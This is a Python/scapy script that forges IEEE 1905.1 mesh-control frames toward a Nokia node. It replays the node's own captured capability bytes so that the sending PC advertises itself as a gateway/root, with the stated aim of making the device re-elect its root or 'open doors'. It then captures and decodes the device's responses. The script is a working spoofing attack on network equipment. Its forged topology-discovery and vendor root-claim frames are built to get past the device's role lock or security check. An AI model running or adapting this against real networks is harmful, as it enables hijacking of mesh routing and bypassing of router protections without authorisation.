"""PC-side Nokia-root spoof toward 193, built from 193's OWN captured 1905.1 bytes.
Goal: advertise the PC as a GATEWAY node on 193's segment so 193 re-elects its root / opens doors.
Unicast to 193 only (195/Beryl untouched). Capture 193's reaction = the 'code'.

Decoded from pc193_*.pcap (193's live frames):
  1905.1 header: ver(1) mtype(2) mid(2) fid(1) flags(1)  + payload
  payload topo TLV: OUI(3) len(1) nodeMAC(6) 0d 00 01 00 0e ... capability block
  OUI seen: c0 01 00 (generic) and 0b 01 97 (carrying Beryl 94:83:c4 info)
"""
import os, sys, struct, time, glob, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH","")

from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]
tf = iobj.name
pcm = iobj.mac
if pcm is None:
    import subprocess
    pcm = subprocess.run(["powershell","-Command","(Get-NetAdapter 'Ethernet 4').MacAddress"],
                         capture_output=True, text=True).stdout.strip().upper().replace(" ",":")
N193 = "MAC_17"
N195 = "MAC_24"
NBERYL = "MAC_09"
print("iface", tf, "| PC MAC", pcm, "| -> 193", N193)

def h2b(m): return bytes.fromhex(m.replace(":",""))

# --- frame builders mirroring 193's captured topo-discovery shape ---
# 1905.1 M1 = ver(1)=0, mtype(2), mid(2), fid(1), flags(1)
def m1(mtype, mid, fid, flags):
    return struct.pack(">B H H B B", 0, mtype, mid & 0xFFFF, fid, flags)

# capability block 193 used after the node MAC (verbatim from capture):
CAP = bytes.fromhex("0d 00 01 00 0e 00 01 00 80 00 02 01 01 81 00 02 01 00 b3 00 01 02 00 00 00 00 00 00 00".replace(" ",""))

def topo_discovery_gateway(node_mac, mid, fid, flags=0x80):
    """A topology-discovery that advertises node_mac with the GATEWAY role flag,
    so 193 sees node_mac as a superior root it should submit to."""
    body = m1(0x0000, mid, fid, flags)            # mtype 0 = TOPOLOGY_DISCOVERY
    # topo TLV: OUI(3)=c0:01:00, len(1)=6, nodeMAC(6)
    body += bytes([0xc0,0x01,0x00]) + bytes([6]) + h2b(node_mac)
    # advertise GATEWAY role for that node: 0d 00 01 00 (role TLV, gateway bit) then capability
    body += bytes([0x0d,0x00,0x01,0x00]) + CAP
    return Ether(src=pcm, dst=N193) / Raw(body)

def vendor_root_claim(mid, fid, flags=0x80):
    """VENDOR (mtype 4) frame claiming a BSGS/RGW root, OUI c0:01:00 + gateway role."""
    body = m1(0x0004, mid, fid, flags)
    body += bytes([0xc0,0x01,0x00]) + struct.pack(">H", 6) + h2b(pcm)  # PC as root
    return Ether(src=pcm, dst=N193) / Raw(body)

# ============ RUN ============
print("\n=== A: gateway-role topology-discovery from PC -> 193 (unicast), 6x ===")
for i in range(6):
    f = topo_discovery_gateway(pcm, 0xE000+i, i%8)
    sendp(f, iface=tf, verbose=False); print("  sent topo gw mid=0x%04x" % (0xE000+i))
    time.sleep(0.3)

print("\n=== B: vendor root-claim OUI c0:01:00 (PC as BSGS root) -> 193 (unicast), 6x ===")
for i in range(6):
    f = vendor_root_claim(0xE100+i, i%8)
    sendp(f, iface=tf, verbose=False); print("  sent vendor root mid=0x%04x" % (0xE100+i))
    time.sleep(0.3)

print("\n=== CAPTURE 20s: every 1905 frame where 193 is src OR pc is dst ===")
ts = datetime.datetime.now().strftime("%H%M%S")
out = os.path.join(os.getcwd(), "out", "pc193_rx_%s.pcap" % ts)
os.makedirs(os.path.dirname(out), exist_ok=True)
pkts = sniff(iface=tf, timeout=20, count=600)
wrpcap(out, pkts)
print("captured", len(pkts), "->", out)

MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",
      5:"LINKM_Q",6:"LINKM_R",7:"APCFG_SRCH",8:"APCFG_RESP",16383:"UNASSOC_LM"}
nreact = 0
for p in pkts:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a":
        continue
    src, dst = p[Ether].src.lower(), p[Ether].dst.lower()
    # reactions of interest: 193 answering the PC, or 193 changing its topology, or PC receiving
    if src == pcm or dst == pcm or src == N193 or dst == N193:
        body = r[14:]
        if len(body) < 7: continue
        mtype = struct.unpack(">H", body[1:3])[0]
        mid = struct.unpack(">H", body[3:5])[0]
        fid = body[5]; flags = body[6]
        mtn = MT.get(mtype, "0x%x"%mtype)
        print("  %s %-10s src=%s dst=%s mid=0x%04x fid=%d flags=0x%02x" %
              (datetime.datetime.now().strftime("%H:%M:%S"), mtn, p[Ether].src, p[Ether].dst, mid, fid, flags))
        print("      ", " ".join("%02x"%b for b in body[:56]))
        nreact += 1
        if nreact >= 20: break
if nreact == 0:
    print("  (no 1905 reaction from 193 in 20s -> 193 did NOT accept/answer the forged root-announce;")
    print("   it either failed 193's 1905 security check or its ROOT lock is device-level, not 1905-driven.)")
print("DONE")

